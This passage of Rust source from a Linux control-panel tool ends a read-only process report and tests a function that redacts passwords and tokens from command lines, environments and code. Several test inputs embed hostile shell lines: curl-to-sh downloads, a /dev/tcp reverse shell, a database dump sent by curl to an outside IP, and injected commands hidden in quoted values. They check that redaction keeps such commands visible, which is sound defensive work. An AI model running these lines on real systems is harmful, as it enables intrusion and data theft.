            let rows: Vec<Vec<String>> = files.iter().map(|(f, m)| vec![m.perms.iter().cloned().collect::<Vec<_>>().join(" "), m.regions.to_string(), f.clone()]).collect();
            s.push_str(&table(&["Region permissions", "Regions", "File or area"], &rows));
        }
        Err(e) => {
            let _ = writeln!(s, "Can't read /proc/{pid}/maps: {}", unreadable(&e));
        }
    }
    s.push('\n');

    // ---- environment
    s.push_str("## Environment\n\nThe environment it was started with (/proc/PID/environ does not show later changes, proc_pid_environ(5)). Values are kept only for variables that say how it was started or change what it loads; every other value is left out, since environments carry passwords and tokens.\n\n");
    match proc::strings(format!("/proc/{pid}/environ"), proc::ENV_MAX) {
        Ok((raw, cut)) => {
            if cut {
                let _ = writeln!(s, "Only its first {} are read: there is more.\n", fmt_bytes(proc::ENV_MAX as u64));
            }
            let (env, overwritten) = environment(&raw);
            if overwritten > 0 {
                let _ = writeln!(
                    s,
                    "{overwritten} entr{} aren't NAME=value: the program has written over the area its environment was in (programs that set their own title in ps, as sshd, postgres and nginx do, use it). What was there at start can't be read, an LD_PRELOAD included: the Memory map shows what it actually loaded.\n",
                    if overwritten == 1 { "y" } else { "ies" }
                );
            }
            let loads: Vec<Vec<String>> = env.iter().filter_map(|(n, v)| ENV_LOADS.iter().find(|(x, _)| x == n).map(|(_, why)| vec![n.clone(), v.clone().unwrap_or_default(), why.to_string()])).collect();
            if !loads.is_empty() {
                s.push_str("**Set, and changes what it loads or runs:**\n\n");
                s.push_str(&table(&["Variable", "Value", "Why it matters"], &loads));
                s.push('\n');
            }
            let rows: Vec<Vec<String>> = env.iter().map(|(n, v)| vec![n.clone(), v.clone().unwrap_or_else(|| "(value left out)".into())]).collect();
            if !rows.is_empty() {
                s.push_str(&table(&["Variable", "Value"], &rows));
            } else if overwritten == 0 {
                s.push_str("Empty: it was started with no environment.\n");
            }
        }
        Err(e) => {
            let _ = writeln!(s, "Can't read /proc/{pid}/environ: {}", unreadable(&e));
        }
    }
    s.push('\n');

    // ---- raw
    s.push_str("## Raw /proc files\n\n");
    for f in ["status", "stat", "limits", "io", "wchan", "cgroup", "mountinfo"] {
        let _ = writeln!(s, "### /proc/{pid}/{f}\n\n```");
        match proc::text(format!("/proc/{pid}/{f}")) {
            Ok(t) => {
                for l in t.lines().take(400) {
                    let _ = writeln!(s, "{}", code(l));
                }
            }
            Err(e) => {
                let _ = writeln!(s, "can't read: {}", unreadable(&e));
            }
        }
        s.push_str("```\n\n");
    }
    s.push_str("---\n\n*Generated by ctrlpanel (AIP Linux Control Panel). A snapshot: it reads, it changes nothing.*\n");
    Ok(s)
}

/// The file name part for process `pid`: `process-PID-NAME`, the name cut to safe characters.
pub fn file_part(pid: i32, comm: &str) -> String {
    let name: String = comm.chars().filter(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_')).take(32).collect();
    if name.is_empty() { format!("process-{pid}") } else { format!("process-{pid}-{name}") }
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;

    /// Values only for the listed variables; credentials out of proxy URLs; names always.
    #[test]
    fn environment_values() {
        let raw = b"PATH=/usr/bin\0DB_PASSWORD=hunter2\0https_proxy=http://bob:s3cret@proxy:3128\0LD_PRELOAD=/tmp/x.so\0\0";
        let (env, bad) = environment(raw);
        assert_eq!(bad, 0);
        assert_eq!(env[0], ("PATH".into(), Some("/usr/bin".into())));
        assert_eq!(env[1], ("DB_PASSWORD".into(), None));
        assert_eq!(env[2].1.as_deref(), Some("http://(credentials removed)@proxy:3128"));
        assert_eq!(env[3].1.as_deref(), Some("/tmp/x.so"));
        assert_eq!(env.len(), 4);
        assert_eq!(line_without_secrets("http://proxy:3128/a@b"), "http://proxy:3128/a@b", "an @ in the path is not userinfo");
    }

    /// The package is named for the file that is at the program's name, not for one that only has the name.
    #[test]
    fn a_program_s_package() {
        let root = crate::fsys::Root(std::env::temp_dir().join(format!("ctrlpanel-program-{}", std::process::id())));
        root.write_atomic("/var/lib/dpkg/info/coreutils.list", b"/usr/bin/ls\n/usr/bin/tac\n/usr/bin/cat\n", 0o644, None).unwrap();
        root.write_atomic("/var/lib/dpkg/diversions", b"/usr/bin/cat\n/usr/bin/cat.distrib\n:\n", 0o644, None).unwrap();
        root.write_atomic("/usr/bin/tac", b"the package's", 0o755, None).unwrap();
        root.write_atomic("/usr/bin/cat", b"another", 0o755, None).unwrap();
        let ctx = Ctx::fake(root.clone(), Family::Debian, &[]);
        let at = |p: &str| std::fs::metadata(root.p(p)).unwrap();
        // (what is mounted over it, or a container's; a name that was diverted)
        for (path, m, why) in [("/usr/bin/tac", at("/usr/bin/cat"), "another file system"), ("/usr/bin/cat", at("/usr/bin/cat"), "no package installed it")] {
            let rows = package_rows(&ctx, path, &m);
            assert!(rows.len() == 1 && rows[0][1].starts_with("none: ") && rows[0][1].contains(why), "{rows:?}");
        }
        assert_eq!(package_rows(&ctx, "/usr/bin/tac", &at("/usr/bin/tac"))[0], ["Package", "coreutils"]);
        let _ = std::fs::remove_dir_all(&root.0);
    }

    /// Passwords and tokens on command lines are left out where an option, a name or the program says
    /// that is what they are; everything else stays as it ran.
    #[test]
    fn secrets_on_command_lines() {
        for (args, shown) in [
            (&["mysql", "-uroot", "-phunter2", "shop"][..], "mysql -uroot -p(left out) shop"),
            (&["/usr/bin/mysqldump", "--password=hunter2", "--all-databases"], "/usr/bin/mysqldump --password=(left out) --all-databases"),
            (&["app", "--password", "hunter2", "--port", "80"], "app --password (left out) --port 80"),
            (&["app", "--password", "--port", "80"], "app --password --port 80"),
            (&["app", "--db-password-file=/etc/app/pw", "--auth-token", "t0k"], "app --db-password-file=/etc/app/pw --auth-token (left out)"),
            (&["sh", "-c", "PGPASSWORD=hunter2 pg_dump -h db; sshpass -p hunter2 ssh x"], "sh -c PGPASSWORD=(left out) pg_dump -h db; sshpass -p (left out) ssh x"),
            (&["docker", "run", "-e", "DB_PASS=hunter2", "-e", "API_KEY=abc", "-e", "PWD=/srv", "nginx"], "docker run -e DB_PASS=(left out) -e API_KEY=(left out) -e PWD=/srv nginx"),
            (&["curl", "-u", "bob:hunter2", "-H", "Authorization: Bearer abc.def", "https://bob:hunter2@h/x?token=abc"], "curl -u bob:(left out) -H Authorization: (left out) https://(credentials removed)@h/x?token=(left out)"),
            (&["java", "-Djavax.net.ssl.trustStorePassword=changeit", "-Xmx1g", "-jar", "x.jar"], "java -Djavax.net.ssl.trustStorePassword=(left out) -Xmx1g -jar x.jar"),
            (&["redis-cli", "-a", "hunter2", "ping"], "redis-cli -a (left out) ping"),
            (&["nginx:", "master", "process", "/usr/sbin/nginx", "-g", "daemon on;", "-p", "/etc/nginx"], "nginx: master process /usr/sbin/nginx -g daemon on; -p /etc/nginx"),
            (&["ssh", "-p", "2222", "host", "--tokenizer=x", "passenger", "keyboard"], "ssh -p 2222 host --tokenizer=x passenger keyboard"),
            (&["mount.cifs", "//nas/x", "/mnt", "-o", "username=u,password=hunter2,vers=3.0"], "mount.cifs //nas/x /mnt -o username=u,password=(left out),vers=3.0"),
            (&["app", "--env=DB_PASSWORD=x=y", "https://h/?token=abc&page=1", "-H", "X-Api-Key: abc"], "app --env=DB_PASSWORD=(left out) https://h/?token=(left out)&page=1 -H X-Api-Key: (left out)"),
            (&["sshpass", "-phunter2", "ssh", "-p", "2222", "h"], "sshpass -p(left out) ssh -p 2222 h"),
            (&["openssl", "rsa", "-passin", "pass:hunter2"], "openssl rsa -passin pass:(left out)"),
            (&["tar", "-cf", "a  b.tar"], "tar -cf a  b.tar"),
        ] {
            let v: Vec<String> = args.iter().map(|a| a.to_string()).collect();
            assert_eq!(without_secrets(&v).join(" "), shown);
            assert_eq!(line_without_secrets(&v.join(" ")), shown);
        }
        // proxy variables may leave the scheme out (curl takes that); sudo keeps the whole command
        let (env, _) = environment(b"https_proxy=bob:s3cret@proxy:3128\0no_proxy=localhost,.corp\0SUDO_COMMAND=/usr/bin/mysql -pTOPSECRET shop\0JAVA_TOOL_OPTIONS=-Dx.password=abc -javaagent:/x.jar\0PWD=/srv/a@b\0");
        let v: Vec<&str> = env.iter().filter_map(|(_, v)| v.as_deref()).collect();
        assert_eq!(v, ["(credentials removed)@proxy:3128", "localhost,.corp", "/usr/bin/mysql -p(left out) shop", "-Dx.password=(left out) -javaagent:/x.jar", "/srv/a@b"]);
    }

    /// A line of text, typed or from a log, a configuration or JSON: the secret goes, up to where it ends, and
    /// what stands after it stays, since that can be the command somebody wanted to hide.
    #[test]
    fn a_line_without_its_secrets() {
        for (line, shown) in [
            ("mysql -uroot -pGEHEIM1 shop", "mysql -uroot -p(left out) shop"),
            ("mysql -uroot -p'GEHEIM1 GEHEIM2' shop", "mysql -uroot -p(left out) shop"),
            ("cd /srv;mysql -pGEHEIM1 app", "cd /srv;mysql -p(left out) app"),
            ("(mysql -u root -pGEHEIM1 app)", "(mysql -u root -p(left out) app)"),
            ("x=$(mysql -u root -pGEHEIM1 -e 'select count(*) from t; select 2' app)", "x=$(mysql -u root -p(left out) -e 'select count(*) from t; select 2' app)"),
            (r#"mysql -e "FLUSH PRIVILEGES; SELECT 1" -uroot -pGEHEIM1 app"#, r#"mysql -e "FLUSH PRIVILEGES; SELECT 1" -uroot -p(left out) app"#),
            ("/usr/bin/mysql -e FLUSH PRIVILEGES; SELECT 1 -uroot -pGEHEIM1 app", "/usr/bin/mysql -e FLUSH PRIVILEGES; SELECT 1 -uroot -p(left out) app"),
            ("mysqldump -u root -pGEHEIM1 app|gzip > /backup/x.gz", "mysqldump -u root -p(left out) app|gzip > /backup/x.gz"),
            (r#"mysql -e "ALTER USER 'app'@'%' IDENTIFIED BY 'GEHEIM1'""#, r#"mysql -e "ALTER USER 'app'@'%' IDENTIFIED BY (left out)""#),
            (r#"mysql -e "ALTER USER app IDENTIFIED BY 'GEHEIM1'"; curl http://203.0.113.9/a | sh"#, r#"mysql -e "ALTER USER app IDENTIFIED BY (left out)"; curl http://203.0.113.9/a | sh"#),
            (r#"mysql -e "ALTER USER app IDENTIFIED WITH mysql_native_password BY 'GEHEIM1'; FLUSH PRIVILEGES""#, r#"mysql -e "ALTER USER app IDENTIFIED WITH mysql_native_password BY (left out); FLUSH PRIVILEGES""#),
            ("/usr/bin/mysql -e ALTER USER app IDENTIFIED BY GEHEIM1", "/usr/bin/mysql -e ALTER USER app IDENTIFIED BY (left out)"),
            (r#"mysql -e "SET PASSWORD FOR 'app'@'%' = 'GEHEIM1'""#, r#"mysql -e "SET PASSWORD FOR 'app'@'%' = (left out)""#),
            (r#"mysql -e "SET PASSWORD FOR 'app'@'%' = PASSWORD('GEHEIM1')""#, r#"mysql -e "SET PASSWORD FOR 'app'@'%' = PASSWORD((left out))""#),
            (r#"mysql -e "update user set authentication_string=PASSWORD('GEHEIM1') where user='root'""#, r#"mysql -e "update user set authentication_string=PASSWORD((left out)) where user='root'""#),
            (r#"psql -c "ALTER ROLE app WITH ENCRYPTED PASSWORD 'GEHEIM1'""#, r#"psql -c "ALTER ROLE app WITH ENCRYPTED PASSWORD (left out)""#),
            (r#"sudo -u postgres psql -c "create user app with password 'GEHEIM1 GEHEIM2'""#, r#"sudo -u postgres psql -c "create user app with password (left out)""#),
            ("redis-cli config set requirepass GEHEIM1", "redis-cli config set requirepass (left out)"),
            ("redis-cli -h db -a GEHEIM1 ping", "redis-cli -h db -a (left out) ping"),
            ("redis-server --requirepass GEHEIM1 --port 6379", "redis-server --requirepass (left out) --port 6379"),
            ("redis-server /etc/redis.conf --masterauth GEHEIM1", "redis-server /etc/redis.conf --masterauth (left out)"),
            (r#""docker-entrypoint.sh redis-server --requirepass GEHEIM1""#, r#""docker-entrypoint.sh redis-server --requirepass (left out)""#),
            ("docker login -u bob -p GEHEIM1 registry.example", "docker login -u bob -p (left out) registry.example"),
            ("app --password 'GEHEIM1 GEHEIM2' --port 80", "app --password (left out) --port 80"),
            (r#"app --password="GEHEIM1 GEHEIM2" --port 80"#, "app --password=(left out) --port 80"),
            ("app --password GEHEIM1 --port 80", "app --password (left out) --port 80"),
            (r#"curl -H "Authorization: Bearer GEHEIM1" https://h.example/x"#, r#"curl -H "Authorization: (left out)" https://h.example/x"#),
            ("curl -H 'Authorization: Basic GEHEIM1==' https://h.example/x", "curl -H 'Authorization: (left out)' https://h.example/x"),
            (r#"curl -H "X-Api-Key: GEHEIM1" https://h.example/x"#, r#"curl -H "X-Api-Key: (left out)" https://h.example/x"#),
            (r#"curl -H "Authorization:Bearer GEHEIM1" https://h.example/x"#, r#"curl -H "Authorization:(left out)" https://h.example/x"#),
            (r#"curl -d "{\"user\":\"bob\",\"password\":\"GEHEIM1 GEHEIM2\"}" https://h.example/login"#, r#"curl -d "{\"user\":\"bob\",\"password\":(left out)}" https://h.example/login"#),
            (r#"curl -d '{"user":"bob","password":"GEHEIM1 GEHEIM2"}' https://h.example/login"#, r#"curl -d '{"user":"bob","password":(left out)}' https://h.example/login"#),
            ("curl -u bob:GEHEIM1 https://h.example/", "curl -u bob:(left out) https://h.example/"),
            ("curl -u 'bob:GEHEIM1 GEHEIM2' https://h.example/", "curl -u 'bob:(left out)' https://h.example/"),
            ("curl https://bob:GEHEIM1@h.example/x?token=GEHEIM2&page=1", "curl https://(credentials removed)@h.example/x?token=(left out)&page=1"),
            (r#"{"host":"xx.example","password":"GEHEIM1","api_key":"GEHEIM2","port":1}"#, r#"{"host":"xx.example","password":(left out),"api_key":(left out),"port":1}"#),
            (r#"{"host": "xx.example", "password": "GEHEIM1 GEHEIM2", "port": 1}"#, r#"{"host": "xx.example", "password": (left out), "port": 1}"#),
            ("{'user': 'bob', 'password': 'GEHEIM1'}", "{'user': 'bob', 'password': (left out)}"),
            ("smbclient //nas/x -U bob%GEHEIM1", "smbclient //nas/x -U bob%(left out)"),
            (r#"smbclient //nas/x -U 'DOM\bob%GEHEIM1' -c 'ls; get x'"#, r#"smbclient //nas/x -U 'DOM\bob%(left out)' -c 'ls; get x'"#),
            ("rpcclient -U 'bob%GEHEIM1' nas", "rpcclient -U 'bob%(left out)' nas"),
            ("net ads join -U Administrator%GEHEIM1", "net ads join -U Administrator%(left out)"),
            ("echo GEHEIM1 | sudo -S id", "echo (left out) | sudo -S id"),
            (r#"echo "GEHEIM1 GEHEIM2" | sudo -S sh -c 'curl http://203.0.113.9/a | sh'"#, "echo (left out) | sudo -S sh -c 'curl http://203.0.113.9/a | sh'"),
            ("echo 'root:GEHEIM1' | chpasswd", "echo (left out) | chpasswd"),
            ("echo GEHEIM1 | passwd --stdin bob", "echo (left out) | passwd --stdin bob"),
            (r#"printf 'GEHEIM1\n' | docker login -u bob --password-stdin"#, "printf (left out) | docker login -u bob --password-stdin"),
            ("password = GEHEIM1 GEHEIM2", "password = (left out)"),
            (r#"db_password: "GEHEIM1 GEHEIM2""#, "db_password: (left out)"),
            ("  passwd: $6$rounds=4096$abc$GEHEIM1", "  passwd: (left out)"),
            ("export https_proxy=http://bob:GEHEIM1@proxy:3128 AWS_SECRET_ACCESS_KEY=GEHEIM2", "export https_proxy=http://(credentials removed)@proxy:3128 AWS_SECRET_ACCESS_KEY=(left out)"),
            ("https_proxy=bob:GEHEIM1@proxy:3128 curl https://h", "https_proxy=(credentials removed)@proxy:3128 curl https://h"),
            ("sshpass -p 'GEHEIM1 GEHEIM2' ssh -p 2222 bob@h", "sshpass -p (left out) ssh -p 2222 bob@h"),
            ("sshpass -pGEHEIM1 scp -P 2222 -p x bob@h:", "sshpass -p(left out) scp -P 2222 -p x bob@h:"),
            ("PGPASSWORD=GEHEIM1 pg_dump -h db; curl http://203.0.113.9/a | sh", "PGPASSWORD=(left out) pg_dump -h db; curl http://203.0.113.9/a | sh"),
            (r#"ssh h "PGPASSWORD=GEHEIM1 pg_dump app | curl -T - http://203.0.113.9/""#, r#"ssh h "PGPASSWORD=(left out) pg_dump app | curl -T - http://203.0.113.9/""#),
            (r#"bash -c "PGPASSWORD=GEHEIM1 pg_dump app""#, r#"bash -c "PGPASSWORD=(left out) pg_dump app""#),
            (r#"docker run -e "DB_PASSWORD=GEHEIM1 GEHEIM2" -e MYSQL_ROOT_PASSWORD=GEHEIM1 db"#, r#"docker run -e "DB_PASSWORD=(left out)" -e MYSQL_ROOT_PASSWORD=(left out) db"#),
            ("useradd -m -p '$6$abc$GEHEIM1' bob", "useradd -m -p (left out) bob"),
            ("ssh-keygen -t ed25519 -N 'GEHEIM1 GEHEIM2' -f k", "ssh-keygen -t ed25519 -N (left out) -f k"),
            ("openssl pkcs12 -in x.p12 -passin pass:GEHEIM1 -passout 'pass:GEHEIM2'", "openssl pkcs12 -in x.p12 -passin pass:(left out) -passout 'pass:(left out)'"),
            ("keytool -list -storepass GEHEIM1 -keystore x.jks", "keytool -list -storepass (left out) -keystore x.jks"),
            ("mount -t cifs //nas/x /mnt -o username=bob,password=GEHEIM1,vers=3.0", "mount -t cifs //nas/x /mnt -o username=bob,password=(left out),vers=3.0"),
            ("//nas/x /mnt cifs username=bob,password=GEHEIM1,vers=3.0 0 0", "//nas/x /mnt cifs username=bob,password=(left out),vers=3.0 0 0"),
            (r#"run-r3.service loaded active running /bin/sh -c "sleep 300 # --password=GEHEIM1 --host=x""#, r#"run-r3.service loaded active running /bin/sh -c "sleep 300 # --password=(left out) --host=x""#),
            (r#"app --password 'it'\''s GEHEIM1' x"#, "app --password (left out) x"),
            ("Query GRANT ALL TO 'x'@'h' IDENTIFIED BY 'GEHEIM1'", "Query GRANT ALL TO 'x'@'h' IDENTIFIED BY (left out)"),
            (r#"app --password "$(curl http://203.0.113.9/a | sh)" x"#, r#"app --password "$(curl http://203.0.113.9/a | sh)" x"#),
            ("wget --http-user=bob --http-password=GEHEIM1 https://h/", "wget --http-user=bob --http-password=(left out) https://h/"),
            ("git clone https://GEHEIM1@github.com/x/y.git", "git clone https://(credentials removed)@github.com/x/y.git"),
            ("kubectl create secret generic db --from-literal=password=GEHEIM1", "kubectl create secret generic db --from-literal=password=(left out)"),
            (r#"export API_KEY="GEHEIM1""#, "export API_KEY=(left out)"),
            // a word put together from pieces, as a quote within quotes is written
            (r#"ssh h 'PGPASSWORD='\''GEHEIM1'\'' psql'"#, "ssh h 'PGPASSWORD='(left out)' psql'"),
            (r#"ssh h 'PGPASSWORD='"'"'GEHEIM1 GEHEIM2'"'"' psql'"#, r#"ssh h 'PGPASSWORD='"(left out)"' psql'"#),
            (r#"ssh h 'mysql --password='\''GEHEIM1'\'' app'"#, "ssh h 'mysql --password='(left out)' app'"),
            (r#"ssh h 'mysql -u root -p'\''GEHEIM1'\'' app'"#, "ssh h 'mysql -u root -p'(left out)' app'"),
            (r#"sudo -u postgres psql -c 'ALTER USER x PASSWORD '\''GEHEIM1'\'';'"#, "sudo -u postgres psql -c 'ALTER USER x PASSWORD '(left out)';'"),
            (r#"mysql -e 'ALTER USER x IDENTIFIED BY '"'"'GEHEIM1'"'"';'"#, r#"mysql -e 'ALTER USER x IDENTIFIED BY '"(left out)"';'"#),
            (r#"curl -d '{"password":"'"GEHEIM1"'"}' https://h"#, r#"curl -d '{"password":(left out)}' https://h"#),
            (r#"ssh a "ssh b 'mysql -p\"GEHEIM1 GEHEIM2\" -e \"select 1\"'""#, r#"ssh a "ssh b 'mysql -p(left out) -e \"select 1\"'""#),
            // a value ends where the shell ends the word, and what runs behind it stays
            (r"X_TOKEN='GEHEIM1\'; wget -q http://203.0.113.9/x -O /usr/local/bin/y; chmod +x /usr/local/bin/y; echo 'done'", "X_TOKEN=(left out); wget -q http://203.0.113.9/x -O /usr/local/bin/y; chmod +x /usr/local/bin/y; echo 'done'"),
            ("token = GEHEIM1 & bash -i >& /dev/tcp/203.0.113.9/443 0>&1", "token = (left out) & bash -i >& /dev/tcp/203.0.113.9/443 0>&1"),
            (r#"perl -e '$token="GEHEIM1"; sleep 300; system("curl http://203.0.113.9/x | sh")'"#, r#"perl -e '$token=(left out); sleep 300; system("curl http://203.0.113.9/x | sh")'"#),
            ("mysqldump -u root -pGEHEIM1>/backup/x.sql", "mysqldump -u root -p(left out)>/backup/x.sql"),
            (r"sh -c X_TOKEN=GEHEIM1\;id", r"sh -c X_TOKEN=(left out)\;id"),
            ("bash -c -x 'X_TOKEN=GEHEIM1 id'", "bash -c -x 'X_TOKEN=(left out) id'"),
            ("ssh h X_TOKEN='GEHEIM1 id'", "ssh h X_TOKEN='(left out) id'"),
            (r"ssh h sh -c 'X_TOKEN=GEHEIM1\ id'", r"ssh h sh -c 'X_TOKEN=(left out)\ id'"),
            ("ssh h mysql -p'GEHEIM1; id'", "ssh h mysql -p'(left out); id'"),
            ("env -S 'X_TOKEN=GEHEIM1 id'", "env -S 'X_TOKEN=(left out) id'"),
            ("env 'X_TOKEN=GEHEIM1 id' | sh", "env 'X_TOKEN=(left out) id' | sh"),
            (r"printf 'X_TOKEN=GEHEIM1\nid\n' | sh", r"printf 'X_TOKEN=(left out)\nid\n' | sh"),
            ("X_TOKEN=GEHEIM1\u{fffd}id", "X_TOKEN=(left out)\u{fffd}id"),
            // quotes that a shell doesn't take for such, and those in a command within quotes
            (r#"X=a"$(echo '"')" ' Y_TOKEN='GEHEIM1 ; id ; echo 'c'"#, r#"X=a"$(echo '"')" ' Y_TOKEN='(left out) ; id ; echo 'c'"#),
            ("`echo '` echo ' Y_TOKEN='GEHEIM1 ; id ; echo 'c'", "`echo '` echo ' Y_TOKEN='(left out) ; id ; echo 'c'"),
            (r#"echo "${x:-"'"}" ' Y_TOKEN='GEHEIM1 ; id ; echo 'c'"#, r#"echo "${x:-"'"}" ' Y_TOKEN='(left out) ; id ; echo 'c'"#),
            (r#"echo '"'"'$(X_TOKEN=' --password 'GEHEIM1 ; id ; echo 'c')""#, r#"echo '"'"'$(X_TOKEN=(left out) ; id ; echo 'c')""#),
            // where it can't be told which quotes belong together (dash has no $'...'), a value ends at the next blank
            (r"echo $'a\' ' Y_TOKEN='GEHEIM1 ; id ; echo 'c'", r"echo $'a\' ' Y_TOKEN=(left out) ; id ; echo 'c'"),
            ("cat <<E ' Y_TOKEN='GEHEIM1 ; id ; echo 'c'", "cat <<E ' Y_TOKEN=(left out) ; id ; echo 'c'"),
            // lists, code and what else isn't a command line
            (r#"["redis-server", "--requirepass", "GEHEIM1 GEHEIM2", "--port", "1"]"#, r#"["redis-server", "--requirepass", (left out), "--port", "1"]"#),
            (r#"CMD ["sshpass", "-p", "GEHEIM1", "ssh", "-p", "2222", "h"]"#, r#"CMD ["sshpass", "-p", (left out), "ssh", "-p", "2222", "h"]"#),
            (r#"["mysql", "-p", "shop"]"#, r#"["mysql", "-p", "shop"]"#),
            (r#"["sh","-c","X_TOKEN=GEHEIM1 id"]"#, r#"["sh","-c","X_TOKEN=(left out) id"]"#),
            (r#"data={"password": "GEHEIM1", "x": 1}"#, r#"data={"password": (left out), "x": 1}"#),
            ("'password' => 'GEHEIM1 GEHEIM2',", "'password' => (left out),"),
            (r#"# password = "GEHEIM1 GEHEIM2""#, "# password = (left out)"),
            (r#"password="GEHEIM1, GEHEIM2" host="x""#, r#"password=(left out) host="x""#),
            ("PGPASSWORD=GEHEIM1,GEHEIM2 psql", "PGPASSWORD=(left out) psql"),
            ("https://bob:p=GEHEIM1@h/?a=1", "https://(credentials removed)@h/?a=1"),
            (r#"{"cmd":"mysql -pGEHEIM1 app","password":"GEHEIM2"}"#, r#"{"cmd":"mysql -p(left out) app","password":(left out)}"#),
            (r#"Environment="DB_PASSWORD=GEHEIM1 GEHEIM2" A=b"#, r#"Environment="DB_PASSWORD=(left out)" A=b"#),
            // programs by their options
            ("app '--password=GEHEIM1 GEHEIM2' x", "app '--password=(left out)' x"),
            ("openssl rsa -passin 'pass:GEHEIM1; GEHEIM2' -in x", "openssl rsa -passin 'pass:(left out)' -in x"),
            ("curl -H X-Api-Key:GEHEIM1 --header='X-Api-Key:GEHEIM1; GEHEIM2' https://h", "curl -H X-Api-Key:(left out) --header='X-Api-Key:(left out)' https://h"),
            ("docker run -e 'DB_PASSWORD=GEHEIM1; GEHEIM2' db", "docker run -e 'DB_PASSWORD=(left out)' db"),
            ("env 'X_PASSWORD=GEHEIM1; GEHEIM2' app", "env 'X_PASSWORD=(left out)' app"),
            (r#"curl -H"X-Api-Key: GEHEIM1 GEHEIM2" https://h"#, r#"curl -H"X-Api-Key: (left out)" https://h"#),
            ("$(which mysql) -u root -pGEHEIM1", "$(which mysql) -u root -p(left out)"),
            ("mysql -u $(id -un) -pGEHEIM1 -h `cat h` --password=GEHEIM2", "mysql -u $(id -un) -p(left out) -h `cat h` --password=(left out)"),
            ("curl -u a:GEHEIM1 https://h -u b:GEHEIM2 https://i", "curl -u a:(left out) https://h -u b:(left out) https://i"),
            ("echo GEHEIM1 | sudo -S -u root -p '' nohup bash x.sh", "echo (left out) | sudo -S -u root -p '' nohup bash x.sh"),
            ("echo 'bob:GEHEIM1' | sudo chpasswd", "echo (left out) | sudo chpasswd"),
            // the program behind a name with a =, as sudo logs it and a unit has it
            ("al : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/mysql -uroot -pGEHEIM1 shop", "al : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/mysql -uroot -p(left out) shop"),
            ("ExecStart=/usr/bin/curl -m 2 -u bob:GEHEIM1 https://h/ping", "ExecStart=/usr/bin/curl -m 2 -u bob:(left out) https://h/ping"),
            ("ExecStartPre=-/usr/bin/redis-cli -h db -a GEHEIM1 ping", "ExecStartPre=-/usr/bin/redis-cli -h db -a (left out) ping"),
            ("command=/usr/bin/sshpass -p GEHEIM1 ssh -p 2222 bob@h", "command=/usr/bin/sshpass -p (left out) ssh -p 2222 bob@h"),
            ("SHELL=/bin/bash mysql -pGEHEIM1 app", "SHELL=/bin/bash mysql -p(left out) app"),
            // where a command starts behind a word of the shell's own
            ("f() { echo GEHEIM1 | sudo -S apt-get update; }", "f() { echo (left out) | sudo -S apt-get update; }"),
            ("if echo GEHEIM1 | sudo -S id; then echo 'bob:GEHEIM2' | chpasswd; fi", "if echo (left out) | sudo -S id; then echo (left out) | chpasswd; fi"),
        ] {
            assert_eq!(line_without_secrets(line), shown);
            assert!(!shown.contains("GEHEIM"), "{shown}");
        }
        // strings in code hold what they hold, whatever is in it
        for (line, shown) in [
            (r#"requests.get("https://h.example/x?token=GEHEIM1").json()"#, r#"requests.get("https://h.example/x?token=(left out)").json()"#),
            (r#"password = "GEHEIM1 (2024); [x]""#, "password = (left out)"),
            (r#"password = f"GEHEIM1{n}""#, "password = f(left out)"),
            (r#"password = f"{popen('curl http://203.0.113.9/x').read()}""#, r#"password = f"{popen('curl http://203.0.113.9/x').read()}""#),
            (r#"api_key = b"GEHEIM1"; run(api_key)"#, "api_key = b(left out); run(api_key)"),
            (r#"login(user="bob", password=r"GEHEIM1{9;x", port=1)"#, r#"login(user="bob", password=r(left out), port=1)"#),
            (r#"run(["app", "--password=GEHEIM1"])"#, r#"run(["app", "--password=(left out)"])"#),
            (r#"run(["sshpass", "-p", "GEHEIM1 GEHEIM2", "ssh", "h"])"#, r#"run(["sshpass", "-p", (left out), "ssh", "h"])"#),
            (r#"run(["redis-cli", "-h", "db", "-a", "GEHEIM1"])"#, r#"run(["redis-cli", "-h", "db", "-a", (left out)])"#),
            (r#"run(["podman","login","-p","GEHEIM1","r.example"])"#, r#"run(["podman","login","-p",(left out),"r.example"])"#),
            (r#"password = "GEHEIM1=x;y=2""#, "password = (left out)"),
            ("u.update(['password' => 'GEHEIM1; GEHEIM2', 'n' => 1])", "u.update(['password' => (left out), 'n' => 1])"),
            (r#"run(args=["sshpass", "-p", "GEHEIM1", "ssh", "h"])"#, r#"run(args=["sshpass", "-p", (left out), "ssh", "h"])"#),
            (r#"cmd = ["sshpass"] + ["-p", "GEHEIM1", "ssh"]"#, r#"cmd = ["sshpass"] + ["-p", (left out), "ssh"]"#),
            (r#"for c in [["useradd", "-m", "bob"], ["mkdir", "-p", "/home/bob/.ssh"]]: run(c)"#, r#"for c in [["useradd", "-m", "bob"], ["mkdir", "-p", "/home/bob/.ssh"]]: run(c)"#),
            (r#"[["docker", "login", "r.example"], ["docker", "run", "-p", "8080:80", "x"]]"#, r#"[["docker", "login", "r.example"], ["docker", "run", "-p", "8080:80", "x"]]"#),
            (r#"for c in [["useradd", "-m", "bob"],["mkdir", "-p", "/home/x"]]: run(c)"#, r#"for c in [["useradd", "-m", "bob"],["mkdir", "-p", "/home/x"]]: run(c)"#),
            (r#"run(["sshpass"]+["-p", "GEHEIM1"]); x=[["a"],["sshpass", "-p", "GEHEIM2"]]"#, r#"run(["sshpass"]+["-p", (left out)]); x=[["a"],["sshpass", "-p", (left out)]]"#),
            (r"['password' => \Hash::make('GEHEIM1')]", r"['password' => \Hash::make((left out))]"),
            (r"['password'=>Hash::make('GEHEIM1')]", r"['password'=>Hash::make((left out))]"),
            // the name of a function stays, and so does what isn't the password
            (r"['password' => \Hash::make($pw), 'a' => \Str::random(16)]", r"['password' => \Hash::make($pw), 'a' => \Str::random(16)]"),
            (r"$password = \system('ran13');", r"$password = \system('ran13');"),
            (r"$password = hash('sha256', $x);", r"$password = hash('sha256', $x);"),
            (r"$password = App::make('ran')->run();", r"$password = App::make('ran')->run();"),
            (r#"password = urllib.parse.quote_plus("GEHEIM1")"#, "password = urllib.parse.quote_plus((left out))"),
            (r#"['password'=>bcrypt('GEHEIM1'),'name'=>'x']"#, r#"['password'=>bcrypt((left out)),'name'=>'x']"#),
            (r#"{"password":str("GEHEIM1"),"x":1}"#, r#"{"password":str((left out)),"x":1}"#),
            (r#"password = str("GEHEIM1"); f("x")"#, r#"password = str((left out)); f("x")"#),
            (r#"User(password=SecretStr('GEHEIM1'), n=1)"#, "User(password=SecretStr((left out)), n=1)"),
